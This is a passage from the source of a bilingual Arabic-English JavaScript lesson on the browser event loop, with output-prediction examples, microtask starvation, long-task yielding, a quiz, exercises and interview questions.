        diagram(t(`
          flowchart TD
            A["خد task واحدة من الـ task queue"] --> B["نفذها لحد ما الـ stack يفضى"]
            B --> C{"فيه microtasks؟"}
            C -->|"أيوه"| D["نفذ أول microtask"]
            D --> C
            C -->|"لأ"| E{"جه وقت frame جديد؟"}
            E -->|"أيوه"| F["requestAnimationFrame callbacks"]
            F --> G["Style ثم Layout ثم Paint"]
            G --> A
            E -->|"لأ"| A
        `, `
          flowchart TD
            A["Take one task from a task queue"] --> B["Run it until the stack is empty"]
            B --> C{"Microtasks pending?"}
            C -->|"yes"| D["Run the oldest microtask"]
            D --> C
            C -->|"no"| E{"Is a frame due?"}
            E -->|"yes"| F["requestAnimationFrame callbacks"]
            F --> G["Style, Layout, Paint"]
            G --> A
            E -->|"no"| A
        `), t('لاحظ: task **واحدة** بس في كل لفة، لكن الـ microtasks **كلها**.', 'Note: only **one** task per iteration, but **all** microtasks.')),
        table(
          [t('النوع', 'Kind'), t('أمثلة', 'Examples'), t('بيتنفذ امتى', 'When it runs')],
          [t('Macrotask (task)', 'Macrotask (task)'), '`setTimeout`, `setInterval`, UI events, `MessageChannel`, `postMessage`, network callbacks, `<script>`', t('واحدة في كل لفة، لما الـ stack يفضى', 'One per iteration, when the stack is empty')],
          [t('Microtask', 'Microtask'), '`.then/.catch/.finally`, `await` continuation, `queueMicrotask`, `MutationObserver`', t('بعد كل task (وبعد كل callback لما الـ stack يفضى)، لحد ما الـ queue تخلص', 'After each task (and after each callback once the stack empties), until the queue is empty')],
          [t('Rendering callback', 'Rendering callback'), '`requestAnimationFrame`, `ResizeObserver`', t('قبل الـ paint في frame جديد', 'Right before paint in a new frame')],
          [t('مش queue أصلًا', 'Not queued at all'), t('الـ executor بتاع `new Promise`، الكود قبل أول `await`', 'The `new Promise` executor, code before the first `await`'), t('**sync** فورًا', '**Synchronously**, immediately')],
        ),
        info(
          "كلمة \"macrotask\" مش موجودة في الـ spec؛ الـ spec بيقول \"task\" بس. الناس بتقول macrotask عشان تفرقها عن الـ microtask. في الـ interview استخدم الاتنين عادي بس اعرف إن الاسم الرسمي task.",
          "The word \"macrotask\" does not appear in the spec, which just says \"task\". People say macrotask to contrast it with microtask. Use either in interviews, but know that the official term is task.",
        ),
      ]),

      sec('predict-basic', t('توقع الـ Output: الأساسيات', 'Output prediction: the basics'), [
        p(
          "الطريقة اللي هنمشي بيها في كل مثال: امشي على الكود الـ **sync** الأول وسجل كل حاجة بتتحط في أي queue، وبعدين فضّي الـ microtasks، وبعدين خد task واحدة وكرر. اكتب الـ queues على ورقة؛ ده اللي بيفرق بين اللي بيخمن واللي فاهم.",
          "The method for every example: walk through the **synchronous** code first and record everything placed in each queue, then drain microtasks, then take one task and repeat. Write the queues down on paper; that is what separates guessing from understanding.",
        ),
        code('javascript', `
          console.log('A');
          setTimeout(() => console.log('B'), 0);
          Promise.resolve().then(() => console.log('C'));
          queueMicrotask(() => console.log('D'));
          console.log('E');
        `, {
          title: t('المثال 1: sync ثم micro ثم macro', 'Example 1: sync, then micro, then macro'),
          notes: [
            [1, 'sync: بيطبع `A` فورًا.', 'Sync: prints `A` immediately.'],
            [2, 'الـ callback بيروح للـ timer، وبعد 0ms بيتحط في الـ **task queue**: `[B]`.', 'The callback goes to the timer and, after 0 ms, into the **task queue**: `[B]`.'],
            [3, 'الـ Promise already fulfilled، فالـ reaction بتتحط في الـ **microtask queue**: `[C]`.', 'The promise is already fulfilled, so its reaction goes to the **microtask queue**: `[C]`.'],
            [4, 'microtask queue بقت `[C, D]`.', 'Microtask queue is now `[C, D]`.'],
            [5, 'sync: `E`. الـ script (اللي هو أول task) خلص.', 'Sync: `E`. The script (the first task) is done.'],
          ],
          output: 'A\nE\nC\nD\nB',
        }),
        table(
          [t('الخطوة', 'Step'), t('بيتنفذ', 'Runs'), 'Microtask queue', 'Task queue', 'Output'],
          ['1', t('الـ script sync', 'Script (sync)'), '[C, D]', '[B]', 'A E'],
          ['2', t('تفضية الـ microtasks', 'Drain microtasks'), '[]', '[B]', 'C D'],
          ['3', t('task: timer', 'Task: timer'), '[]', '[]', 'B'],
        ),
        code('javascript', `
          Promise.resolve()
            .then(() => console.log('a1'))
            .then(() => console.log('a2'));

          Promise.resolve()
            .then(() => console.log('b1'))
            .then(() => console.log('b2'));
        `, {
          title: t('المثال 2: الـ chains بتتداخل', 'Example 2: chains interleave'),
          notes: [
            [2, 'بس `a1` بيتحط في الـ queue. الـ `then` التانية مستنية الـ Promise اللي راجع من الأولى.', 'Only `a1` is queued. The second `then` waits for the promise returned by the first.'],
            [6, 'الـ queue: `[a1, b1]`. لما `a1` يخلص بيضيف `a2` في **آخر** الـ queue، يعني بعد `b1`.', 'Queue: `[a1, b1]`. When `a1` finishes it appends `a2` to the **end**, i.e. after `b1`.'],
          ],
          output: 'a1\nb1\na2\nb2',
        }),
        tip(
          "قاعدة ذهبية: كل `.then` في chain بتاخد **tick** (microtask) لوحدها. فاتنين chains بيمشوا \"خطوة خطوة\" مع بعض زي سوستة الجاكيت.",
          "Golden rule: every `.then` in a chain costs its own **tick** (microtask). Two chains therefore advance step by step, interleaved like a zipper.",
        ),
      ]),

      sec('predict-async-await', t('توقع الـ Output مع async/await', 'Output prediction with async/await'), [
        p(
          "زي ما شفنا في [[browser-async-await]]، الكود اللي **قبل** أول `await` بيتنفذ sync عادي. الـ `await` بيوقف الـ function ويسجل **باقيها** كـ microtask لما الـ Promise يتحسم. الـ caller بيكمل فورًا.",
          "As we saw in [[browser-async-await]], code **before** the first `await` runs synchronously. `await` suspends the function and schedules **the rest of it** as a microtask once the awaited promise settles. The caller continues immediately.",
        ),
        code('javascript', `
          async function one() {
            console.log('1');
            await two();
            console.log('2');
          }
          async function two() {
            console.log('3');
          }

          console.log('4');
          setTimeout(() => console.log('5'), 0);
          one();
          Promise.resolve().then(() => console.log('6'));
          console.log('7');
        `, {
          title: t('المثال 3: الكلاسيكي بتاع الـ interviews', 'Example 3: the interview classic'),
          notes: [
            [10, 'sync: `4`.', 'Sync: `4`.'],
            [11, 'Task queue: `[5]`.', 'Task queue: `[5]`.'],
            [12, 'بننادي `one()`: بيطبع `1` sync، وبعدين بينادي `two()` اللي بيطبع `3` sync ويرجع Promise fulfilled.', 'Calling `one()`: prints `1` synchronously, then calls `two()`, which prints `3` synchronously and returns a fulfilled promise.'],
            [3, 'الـ `await` بيعلق `one` ويحط باقيها (`log 2`) في الـ microtasks: `[cont-one]`. والـ control بيرجع للسطر 13.', '`await` suspends `one` and queues its continuation (`log 2`) as a microtask: `[cont-one]`. Control returns to line 13.'],
            [13, 'الـ microtasks بقت `[cont-one, 6]`.', 'Microtasks: `[cont-one, 6]`.'],
            [14, 'sync: `7`. الـ script خلص، نفضي الـ microtasks: `2` ثم `6`. وبعدين الـ task: `5`.', 'Sync: `7`. The script ends; drain microtasks: `2`, then `6`. Then the task: `5`.'],
          ],
          output: '4\n1\n3\n7\n2\n6\n5',
        }),
        code('javascript', `
          const p = new Promise((resolve) => {
            console.log('exec');
            resolve('res');
            console.log('after resolve');
          });
          p.then((v) => console.log(v));
          console.log('end');
        `, {
          title: t('المثال 4: الـ executor sync', 'Example 4: the executor is synchronous'),
          notes: [
            [2, 'الـ executor بيتنفذ **فورًا** جوه `new Promise`.', 'The executor runs **immediately** inside `new Promise`.'],
            [3, 'الـ `resolve` مش `return`: الكود اللي بعده بيكمل عادي.', '`resolve` is not `return`: the code after it keeps running.'],
            [6, 'الـ handler بيتحط microtask لأن الـ Promise already fulfilled.', 'The handler is queued as a microtask because the promise is already fulfilled.'],
          ],
          output: 'exec\nafter resolve\nend\nres',
        }),
        h('مثال متقدم: `return` لـ Promise من async function', 'Advanced: returning a promise from an async function'),
        code('javascript', `
          async function f() { return Promise.resolve('f'); }
          async function g() { return 'g'; }

          f().then(console.log);
          g().then(console.log);
          Promise.resolve()
            .then(() => console.log('x1'))
            .then(() => console.log('x2'))
            .then(() => console.log('x3'));
        `, {
          title: t('ليه `f` اتأخر؟', 'Why is `f` late?'),
          notes: [
            [1, 'لما async function ترجع **Promise**، الـ Promise الخارجي لازم "يتبع" الداخلي. ده بياخد tick زيادة عشان يسجل `then` على الداخلي، وtick كمان عشان النتيجة تعدي. يعني تقريبًا 3 ticks بدل 1.', 'When an async function returns a **promise**, the outer promise must "adopt" the inner one. That costs an extra tick to call `then` on the inner promise and another for the value to pass through, about 3 ticks instead of 1.'],
            [2, 'قيمة عادية: الـ Promise بيتحسم فورًا، وتيك واحد للـ handler.', 'A plain value settles immediately, one tick for the handler.'],
          ],
          output: 'g\nx1\nx2\nf\nx3',
        }),
        warn(
          "ما تبنيش logic بيعتمد على عدد الـ ticks ده؛ ده تفصيلة في الـ spec ممكن تتغير وصعب حد يقراها. الهدف إنك تفهم إن الـ Promises بتتنفذ في الـ microtask queue بالترتيب، مش إنك تحفظ الأرقام.",
          "Never build logic that depends on these tick counts; it is a spec detail that is hard to read and has changed before. The goal is understanding that promise reactions run in microtask order, not memorizing numbers.",
        ),
      ]),

      sec('predict-nested', t('توقع الـ Output: Tasks و Microtasks متداخلين', 'Output prediction: nested tasks and microtasks'), [
        code('javascript', `
          setTimeout(() => {
            console.log('t1');
            Promise.resolve().then(() => console.log('p-inside-t1'));
          }, 0);
          setTimeout(() => console.log('t2'), 0);

          Promise.resolve().then(() => {
            console.log('p1');
            setTimeout(() => console.log('t3'), 0);
          });
          console.log('sync');
        `, {
          title: t('المثال 5: microtask جوه task و task جوه microtask', 'Example 5: a microtask inside a task, a task inside a microtask'),
          notes: [
            [1, 'Tasks: `[t1]`.', 'Tasks: `[t1]`.'],
            [5, 'Tasks: `[t1, t2]`.', 'Tasks: `[t1, t2]`.'],
            [7, 'Microtasks: `[p1]`.', 'Microtasks: `[p1]`.'],
            [9, 'لما `p1` يتنفذ بيضيف `t3` في **آخر** الـ tasks: `[t1, t2, t3]`.', 'When `p1` runs it appends `t3` to the **end** of the tasks: `[t1, t2, t3]`.'],
            [3, 'لما `t1` يتنفذ، الـ microtask بتاعه بيتنفذ **قبل** `t2`، لأن الـ microtasks بتتفضى بعد كل task.', 'When `t1` runs, its microtask executes **before** `t2`, because microtasks are drained after every task.'],
          ],
          output: 'sync\np1\nt1\np-inside-t1\nt2\nt3',
        }),
        table(
          [t('اللفة', 'Iteration'), t('الـ task', 'Task'), t('الـ microtasks بعدها', 'Microtasks after it'), 'Output'],
          ['1', t('الـ script', 'Script'), 'p1', 'sync, p1'],
          ['2', 't1', 'p-inside-t1', 't1, p-inside-t1'],
          ['3', 't2', '—', 't2'],
          ['4', 't3', '—', 't3'],
        ),
        h('الـ Click الحقيقي مقابل `el.click()`', 'A real click versus `el.click()`'),
        p(
          "ده سؤال بيفرز الـ seniors. لما المستخدم يدوس فعلًا، الـ browser بينادي كل listener كـ callback منفصل، والـ stack بيفضى بين كل listener والتاني، فالـ microtasks بتتنفذ في النص. لكن لما **إنت** تنادي `button.click()` من الكود، الـ listeners بيتنفذوا جوه الـ stack بتاعك، فالـ stack مش بيفضى غير لما السكريبت كله يخلص.",
          "This one separates seniors from the rest. On a real user click, the browser invokes each listener as a separate callback, and the stack empties between listeners, so microtasks run in between. When **your code** calls `button.click()`, the listeners run inside your stack, so it does not empty until your script finishes.",
        ),
        code('javascript', `
          const btn = document.querySelector('button');
          btn.addEventListener('click', () => {
            Promise.resolve().then(() => console.log('M1'));
            console.log('L1');
          });
          btn.addEventListener('click', () => {
            Promise.resolve().then(() => console.log('M2'));
            console.log('L2');
          });

          // A) user clicks the button
          // B) btn.click();
        `, {
          notes: [
            [11, 'click حقيقي: `L1 M1 L2 M2`.', 'Real click: `L1 M1 L2 M2`.'],
            [12, 'من الكود: `L1 L2 M1 M2`، لأن `btn.click()` نفسه لسه على الـ stack.', 'Programmatic: `L1 L2 M1 M2`, because `btn.click()` itself is still on the stack.'],
          ],
          output: 'User click:   L1 M1 L2 M2\nbtn.click():  L1 L2 M1 M2',
        }),
        playground({
          title: t('جرب الفرق بنفسك', 'Try the difference yourself'),
          html: `
            <button id="btn">Click me (real click)</button>
            <button id="prog">Call btn.click() from code</button>
          `,
          js: `
            const btn = document.getElementById('btn');
            btn.addEventListener('click', () => {
              Promise.resolve().then(() => console.log('M1'));
              console.log('L1');
            });
            btn.addEventListener('click', () => {
              Promise.resolve().then(() => console.log('M2'));
              console.log('L2');
            });
            document.getElementById('prog').onclick = () => {
              console.log('--- programmatic ---');
              btn.click();
            };
          `,
        }),
      ]),

      sec('starvation-long-tasks', t('الـ Starvation والـ Long Tasks', 'Starvation and long tasks'), [
        p(
          "عشان الـ microtask queue بتتفضى **لحد ما تخلص**، لو كل microtask بتضيف واحدة جديدة، الـ queue عمرها ما هتخلص. النتيجة: لا timers ولا clicks ولا rendering. الصفحة بتتجمد زي `while(true)` بالظبط. ده اسمه **microtask starvation**. أما الـ `setTimeout` المتكرر فمش بيجمد الصفحة، لأن كل مرة بيروح **آخر** الـ task queue والـ browser بيلحق يعمل render.",
          "Because the microtask queue is drained **until empty**, if each microtask queues another, the queue never ends. Result: no timers, no clicks, no rendering. The page freezes exactly like `while (true)`. This is **microtask starvation**. A recursive `setTimeout` does not freeze the page, because each callback goes to the **back** of the task queue and the browser gets to render in between.",
        ),
        code('javascript', `
          // Freezes the tab: the microtask queue never empties
          function forever() {
            queueMicrotask(forever);
          }

          // Does NOT freeze: each call is a new task, rendering can happen between them
          function polite() {
            setTimeout(polite, 0);
          }
        `, {
          notes: [
            [3, 'كل microtask بتضيف التالية قبل ما الـ queue تفضى، فالـ event loop مش بيوصل للـ rendering أبدًا.', 'Each microtask queues the next before the queue empties, so the loop never reaches rendering.'],
            [8, 'task جديدة كل مرة. الـ CPU شغال بس الصفحة لسه بترد.', 'A new task every time. The CPU is busy, but the page stays responsive.'],
          ],
        }),
        p(
          "أي task بتاخد أكتر من **50ms** اسمها **long task**، وبتأثر على مقياس **INP** (Interaction to Next Paint) بتاع Core Web Vitals. الحل إنك تقسم الشغل الكبير لـ chunks وترجع للـ event loop بين كل chunk والتاني (\"yield to the main thread\"). خلي بالك: الـ `await Promise.resolve()` **مش** بيعمل yield حقيقي، لأنه microtask والـ rendering مش هيحصل في النص.",
          "Any task longer than **50 ms** is a **long task**, and it hurts **INP** (Interaction to Next Paint) in Core Web Vitals. The fix is to split large work into chunks and return to the event loop between them (\"yielding to the main thread\"). Careful: `await Promise.resolve()` is **not** a real yield, because it is a microtask and no rendering happens in between.",
        ),
        code('javascript', `
          function yieldToMain() {
            if (globalThis.scheduler?.yield) return scheduler.yield();
            return new Promise((resolve) => setTimeout(resolve, 0));
          }

          async function processAll(items, handle) {
            let last = performance.now();
            for (const item of items) {
              handle(item);
              if (performance.now() - last > 40) {
                await yieldToMain();
                last = performance.now();
              }
            }
          }
        `, {
          title: t('تقسيم long task بشكل آمن', 'Splitting a long task safely'),
          notes: [
            [2, '`scheduler.yield()` بيرجع للـ event loop ويكمل بأولوية عالية (قبل tasks تانية جديدة).', '`scheduler.yield()` returns to the event loop and resumes with high priority (ahead of other new tasks).'],
            [3, 'الـ fallback: macrotask جديدة بتدي الـ browser فرصة يعمل render ويستقبل input.', 'Fallback: a new macrotask lets the browser render and handle input.'],
            [10, 'بنعمل yield كل ~40ms بدل كل عنصر، عشان الـ overhead ما يبقاش كبير.', 'Yield roughly every 40 ms instead of every item to keep overhead low.'],
          ],
        }),
        version(
          "`scheduler.yield()` متاح في Chromium 129+ وبدأ يوصل للـ browsers التانية. دايمًا اعمل feature detection وخلي `setTimeout` fallback. للشغل اللي فعلًا تقيل (parsing ملفات كبيرة، image processing) استخدم **Web Worker** بدل ما تقسمه على الـ main thread.",
          "`scheduler.yield()` ships in Chromium 129+ and is rolling out to other engines. Always feature-detect with a `setTimeout` fallback. For genuinely heavy work (parsing large files, image processing), use a **Web Worker** instead of chunking on the main thread.",
        ),
      ]),

      sec('raf-and-node', t('الـ requestAnimationFrame والفرق مع Node', 'requestAnimationFrame and how Node differs'), [
        p(
          "الـ `requestAnimationFrame(cb)` مش task ومش microtask. الـ browser بينفذه **مرة في كل frame، قبل الـ paint مباشرة**، وبيوقفه في الـ tabs المخفية. ده المكان الصح لأي animation أو قراءة/كتابة للـ layout مرتبطة بالشاشة. هنتعمق في ده في [[browser-rendering]].",
          "`requestAnimationFrame(cb)` is neither a task nor a microtask. The browser runs it **once per frame, right before paint**, and pauses it in hidden tabs. It is the right place for animations and screen-synchronized layout reads and writes. We go deeper in [[browser-rendering]].",
        ),
        code('javascript', `
          setTimeout(() => console.log('timeout'), 0);
          requestAnimationFrame(() => console.log('raf'));
          Promise.resolve().then(() => console.log('micro'));
          console.log('sync');
        `, {
          notes: [
            [2, 'الترتيب بين `raf` و `timeout` **مش مضمون**: بيعتمد على امتى الـ frame الجاي في اللحظة دي.', 'The order of `raf` versus `timeout` is **not guaranteed**: it depends on when the next frame is due.'],
          ],
          output: 'sync\nmicro\ntimeout   (usually; raf may come first)\nraf',
        }),
        p(
          "الـ Node عنده نفس الفكرة بس الـ event loop متقسم لـ **phases** (timers، poll، check...) وفيه queue زيادة اسمها `process.nextTick` بتتنفذ **قبل** الـ Promise microtasks، و `setImmediate` بيتنفذ في الـ check phase. التفاصيل في [[node|موديول Node.js]].",
          "Node follows the same idea, but its loop is split into **phases** (timers, poll, check…), and it adds a `process.nextTick` queue that runs **before** promise microtasks, plus `setImmediate`, which runs in the check phase. Details are in the [[node|Node.js module]].",
        ),
        table(
          [t('الـ API', 'API'), 'Browser', 'Node'],
          ['`queueMicrotask` / `then`', t('microtask', 'microtask'), t('microtask (بعد `nextTick`)', 'microtask (after `nextTick`)')],
          ['`process.nextTick`', t('مش موجود', 'Not available'), t('queue خاصة، أولوية أعلى من الـ Promises', 'Own queue, higher priority than promises')],
          ['`setTimeout(fn, 0)`', t('task، ممكن يتعمله clamp لـ 4ms لو nested', 'Task, may be clamped to 4 ms when nested'), t('timers phase، أقل حاجة 1ms', 'Timers phase, minimum 1 ms')],
          ['`setImmediate`', t('مش موجود', 'Not available'), t('check phase', 'Check phase')],
          ['`requestAnimationFrame`', t('قبل الـ paint', 'Before paint'), t('مش موجود', 'Not available')],
        ),
      ]),

      sec('mistakes-best', t('أخطاء شائعة وأفضل الممارسات', 'Common mistakes and best practices'), [
        mistake(
          "إنك تفتكر إن `setTimeout(fn, 0)` بيتنفذ قبل `.then`. العكس: أي microtask موجودة بتتنفذ قبل أي task جديدة.",
          "Believing `setTimeout(fn, 0)` runs before `.then`. The opposite is true: pending microtasks always run before the next task.",
        ),
        mistake(
          "إنك تفتكر إن الـ executor بتاع `new Promise` أو الكود قبل أول `await` async. الاتنين **sync**.",
          "Assuming the `new Promise` executor or the code before the first `await` is asynchronous. Both are **synchronous**.",
        ),
        mistake(
          "إنك تحاول تعمل yield بـ `await null` أو `await Promise.resolve()` جوه loop تقيلة وتستغرب إن الـ spinner مش بيتحرك. ده microtask، الـ rendering مش هيحصل.",
          "Trying to yield with `await null` or `await Promise.resolve()` in a heavy loop and wondering why the spinner is stuck. That is a microtask; rendering never gets a chance.",
        ),
        best(
          "لما تتوقع output: اكتب 3 أعمدة (Output، Microtasks، Tasks) وامشي سطر سطر. ده نفس اللي بتعمله على السبورة في الـ interview.",
          "When predicting output, write three columns (Output, Microtasks, Tasks) and walk line by line. It is exactly what you would do on a whiteboard in an interview.",
        ),
        best(
          "استخدم `queueMicrotask` لما محتاج تأجل حاجة لحد ما الـ sync code يخلص بس **قبل** الـ render (مثلًا batching لـ state updates)، واستخدم `setTimeout`/`scheduler.yield` لما محتاج تدي الـ browser نفس.",
          "Use `queueMicrotask` to defer work until the current synchronous code finishes but **before** rendering (e.g. batching state updates). Use `setTimeout` or `scheduler.yield` when you need to let the browser breathe.",
        ),
        info(
          "الـ frameworks بتستخدم ده كله: Vue و Angular signals و React بيعملوا batching للـ updates في microtask واحدة، عشان عشر تغييرات sync يعملوا render واحد بس.",
          "Frameworks rely on all of this: Vue, Angular signals and React batch updates into a single microtask so ten synchronous changes cause one render.",
        ),
      ]),
    ],
    quiz: [
      {
        q: t('إيه الـ output؟ `setTimeout(()=>log(1)); Promise.resolve().then(()=>log(2)); log(3);`', 'What is printed? `setTimeout(()=>log(1)); Promise.resolve().then(()=>log(2)); log(3);`'),
        options: ['1 2 3', '3 2 1', '3 1 2', '2 3 1'],
        answer: 1,
        explanation: t('الـ sync الأول (3)، بعدين الـ microtask (2)، بعدين الـ task (1).', 'Sync first (3), then the microtask (2), then the task (1).'),
        difficulty: 'beginner',
      },
      {
        q: t('بعد ما task واحدة تخلص، الـ event loop بينفذ كام microtask؟', 'After a single task finishes, how many microtasks does the event loop run?'),
        options: [t('واحدة بس', 'Exactly one'), t('كلهم، حتى اللي اتضافوا وهو بيفضي', 'All of them, including ones added during draining'), t('اللي كانوا موجودين قبل الـ task بس', 'Only those queued before the task'), t('ولا واحدة لحد الـ frame الجاي', 'None until the next frame')],
        answer: 1,
        explanation: t('الـ microtask checkpoint بيفضي الـ queue لحد ما تبقى فاضية، وعشان كده ممكن يحصل starvation.', 'The microtask checkpoint drains the queue until empty, which is why starvation is possible.'),
        difficulty: 'intermediate',
      },
      {
        q: t('أنهي واحد من دول بيدي الـ browser فرصة يعمل render جوه loop تقيلة؟', 'Which of these lets the browser render inside a heavy loop?'),
        options: ['`await Promise.resolve()`', '`queueMicrotask(next)`', '`await new Promise(r => setTimeout(r, 0))`', '`await null`'],
        answer: 2,
        explanation: t('الـ setTimeout بيعمل task جديدة، فالـ event loop يقدر يعمل rendering ويعالج input قبلها. الباقي microtasks.', 'setTimeout creates a new task, so the loop can render and process input before it. The rest are microtasks.'),
        difficulty: 'intermediate',
      },
      {
        q: t('إيه الـ output؟ `async function a(){ log(1); await null; log(2); } a(); log(3);`', 'What is printed? `async function a(){ log(1); await null; log(2); } a(); log(3);`'),
        options: ['1 2 3', '1 3 2', '3 1 2', '3 2 1'],
        answer: 1,
        explanation: t('الـ `1` sync قبل الـ await، بعدين الـ caller يكمل (`3`)، والـ continuation microtask (`2`).', '`1` is synchronous before the await, then the caller continues (`3`), then the continuation microtask (`2`).'),
        difficulty: 'intermediate',
      },
      {
        q: t('مع click حقيقي على زرار عليه listenerين كل واحد بيعمل `then(log M)` ثم `log L`، إيه الترتيب؟', 'For a real click on a button with two listeners, each doing `then(log M)` then `log L`, what is the order?'),
        options: ['L1 L2 M1 M2', 'L1 M1 L2 M2', 'M1 M2 L1 L2', 'M1 L1 M2 L2'],
        answer: 1,
        explanation: t('في الـ click الحقيقي الـ stack بيفضى بعد كل listener، فالـ microtasks بتتنفذ في النص.', 'With a real click the stack empties after each listener, so microtasks run between them.'),
        difficulty: 'advanced',
      },
    ],
    exercises: [
      {
        title: t('توقع ثم اتأكد', 'Predict, then verify'),
        difficulty: 'intermediate',
        requirements: [
          t('من غير ما تشغل الكود اللي في الحل، اكتب الـ output المتوقع مع جدول بالـ queues في كل خطوة.', 'Without running the solution code, write the expected output with a table of queue contents at each step.'),
          t('شغله في الـ console وقارن. لو فيه اختلاف، حدد السطر اللي فهمته غلط.', 'Run it in the console and compare. If anything differs, identify the line you misread.'),
        ],
        hints: [
          t('افتكر إن الـ `async` function بتتنفذ sync لحد أول `await`.', 'Remember an `async` function runs synchronously until its first `await`.'),
          t('الـ microtask اللي جوه timer بتتنفذ قبل الـ timer اللي بعده.', 'A microtask queued inside a timer runs before the next timer.'),
        ],
        expected: t('`S1 A1 S2 P1 A2 P2 T1 TP T2`', '`S1 A1 S2 P1 A2 P2 T1 TP T2`'),
        solution: {
          lang: 'javascript',
          code: `
console.log('S1');

setTimeout(() => {
  console.log('T1');
  Promise.resolve().then(() => console.log('TP'));
}, 0);

async function run() {
  console.log('A1');
  await null;
  console.log('A2');
}

Promise.resolve()
  .then(() => console.log('P1'))
  .then(() => console.log('P2'));

run();
setTimeout(() => console.log('T2'), 0);
console.log('S2');

// Sync:        S1, A1, S2      micro: [P1, A2]   tasks: [T1, T2]
// Drain micro: P1 (queues P2), A2, P2
// Task T1:     T1 (queues TP), drain: TP
// Task T2:     T2
`,
        },
        explanation: t(
          'الـ `P1` اتسجل قبل الـ continuation بتاع `run` لأن `Promise.resolve().then` اتنادت الأول. الـ `P2` بيتضاف لما `P1` يخلص، فييجي بعد `A2`. والـ `TP` بيتنفذ بين `T1` و `T2`.',
          '`P1` is queued before `run`\'s continuation because `Promise.resolve().then` was called first. `P2` is queued when `P1` finishes, so it lands after `A2`. `TP` runs between `T1` and `T2`.',
        ),
      },
      {
        title: t('اعمل progress bar ما بيجمدش الصفحة', 'Build a progress bar that does not freeze the page'),
        difficulty: 'advanced',
        requirements: [
          t('function `sumPrimes(limit, onProgress)` بتحسب مجموع الأعداد الأولية لحد `limit` (مثلًا 3,000,000).', 'Write `sumPrimes(limit, onProgress)` that sums primes up to `limit` (e.g. 3,000,000).'),
          t('لازم ترجع للـ event loop كل ~16ms عشان الـ progress يتحدث على الشاشة.', 'It must yield to the event loop about every 16 ms so progress is painted.'),
          t('ترجع Promise بالنتيجة.', 'Return a promise of the result.'),
        ],
        hints: [t('`performance.now()` لقياس الوقت.', 'Use `performance.now()` to measure time.'), t('`await new Promise(r => setTimeout(r))`', '`await new Promise(r => setTimeout(r))`')],
        solution: {
          lang: 'javascript',
          code: `
const isPrime = (n) => {
  if (n < 2) return false;
  for (let i = 2; i * i <= n; i++) if (n % i === 0) return false;
  return true;
};

const yieldToMain = () =>
  globalThis.scheduler?.yield
    ? scheduler.yield()
    : new Promise((r) => setTimeout(r, 0));

async function sumPrimes(limit, onProgress) {
  let sum = 0;
  let sliceStart = performance.now();
  for (let n = 2; n <= limit; n++) {
    if (isPrime(n)) sum += n;
    if (performance.now() - sliceStart > 16) {
      onProgress(n / limit);
      await yieldToMain();
      sliceStart = performance.now();
    }
  }
  onProgress(1);
  return sum;
}

// usage
const bar = document.querySelector('progress');
sumPrimes(3_000_000, (r) => (bar.value = r)).then((s) => console.log('sum', s));
`,
        },
        explanation: t(
          'كل ما الـ slice يعدي 16ms بنرجع للـ event loop بـ task جديدة، فالـ browser يرسم الـ progress ويستقبل clicks. لو استخدمنا `await Promise.resolve()` بدل كده الـ bar مش هيتحرك غير في الآخر.',
          'Whenever a slice exceeds 16 ms we return to the event loop via a new task, so the browser paints the progress and handles clicks. With `await Promise.resolve()` instead, the bar would only move at the very end.',
        ),
      },
    ],
    interview: [
      {
        q: t('اشرح الـ event loop في الـ browser.', 'Explain the browser event loop.'),
        a: t(
          'الـ JS بيشتغل على thread واحد بـ call stack واحد. الـ async APIs (timers، network، events) بتشتغل في الـ browser، ولما تخلص بتحط callbacks في **task queues**. الـ Promise reactions و `queueMicrotask` بيروحوا **microtask queue**. في كل لفة الـ event loop بياخد **task واحدة**، ينفذها لحد ما الـ stack يفضى، **يفضي كل الـ microtasks**، وبعدين لو فيه frame مستحق ينفذ `requestAnimationFrame` ويعمل style/layout/paint. وبعدين يكرر.',
          'JS runs on one thread with one call stack. Async APIs (timers, network, events) run in the browser and, when done, put callbacks into **task queues**. Promise reactions and `queueMicrotask` go to the **microtask queue**. Each iteration the loop takes **one task**, runs it until the stack is empty, **drains all microtasks**, then, if a frame is due, runs `requestAnimationFrame` callbacks and does style/layout/paint. Then it repeats.',
        ),
        level: 'junior',
        kind: 'concept',
        followUps: [
          t('ليه الـ Promise.then بيتنفذ قبل setTimeout 0؟', 'Why does Promise.then run before setTimeout 0?'),
          t('فين الـ rendering في الصورة دي؟', 'Where does rendering fit in?'),
        ],
        mistakes: [
          t('إنك تقول إن الـ event loop جزء من V8.', 'Saying the event loop is part of V8.'),
          t('إنك تنسى إن الـ microtasks بتتفضى كلها مش واحدة واحدة.', 'Forgetting that microtasks are drained entirely, not one per iteration.'),
        ],
      },
      {
        q: t('الصفحة بتتجمد، والـ profiler بيقول مفيش long task واحدة بس فيه microtasks كتير جدًا. إيه اللي بيحصل وإزاي تصلحه؟', 'The page freezes; the profiler shows no single long task but an enormous number of microtasks. What is happening and how do you fix it?'),
        a: t(
          'غالبًا **microtask starvation**: كود (مثلًا recursive promise chain أو `queueMicrotask` بيسجل نفسه، أو `MutationObserver` بيعدل الـ DOM اللي بيراقبه) بيضيف microtasks بشكل مستمر، والـ event loop مش بيوصل للـ rendering ولا للـ input. الحل: اكسر الـ loop، أو حول الـ scheduling لـ macrotask (`setTimeout`، `MessageChannel`، `scheduler.yield`)، أو اعمل batching وتأكد إن الـ observer ما بيعدلش في الحاجة اللي بيراقبها.',
          'Most likely **microtask starvation**: code (a recursive promise chain, a self-rescheduling `queueMicrotask`, or a `MutationObserver` that mutates what it observes) keeps queueing microtasks, so the loop never reaches rendering or input. Fix it by breaking the cycle, moving the scheduling to a macrotask (`setTimeout`, `MessageChannel`, `scheduler.yield`), or batching changes and making sure the observer does not mutate what it watches.',
        ),
        level: 'advanced',
        kind: 'debugging',
        followUps: [t('إزاي تقيس INP؟', 'How would you measure INP?')],
      },
      {
        q: t('اكتب كود يطبع `A C B` باستخدام setTimeout و Promise بس، وفسّر.', 'Write code that prints `A C B` using only setTimeout and a promise, and explain it.'),
        a: t(
          'بنطبع `A` sync، نحط `B` في timer، ونحط `C` في `then`. الـ microtask بتتنفذ بعد الـ script وقبل الـ timer.',
          'Print `A` synchronously, schedule `B` with a timer and `C` with `then`. The microtask runs after the script and before the timer.',
        ),
        level: 'beginner',
        kind: 'coding',
        code: { lang: 'javascript', code: "console.log('A');\nsetTimeout(() => console.log('B'), 0);\nPromise.resolve().then(() => console.log('C'));" },
      },
      {
        q: t('إيه الفرق بين `process.nextTick` و `queueMicrotask` و `setImmediate`؟', 'What is the difference between `process.nextTick`, `queueMicrotask` and `setImmediate`?'),
        a: t(
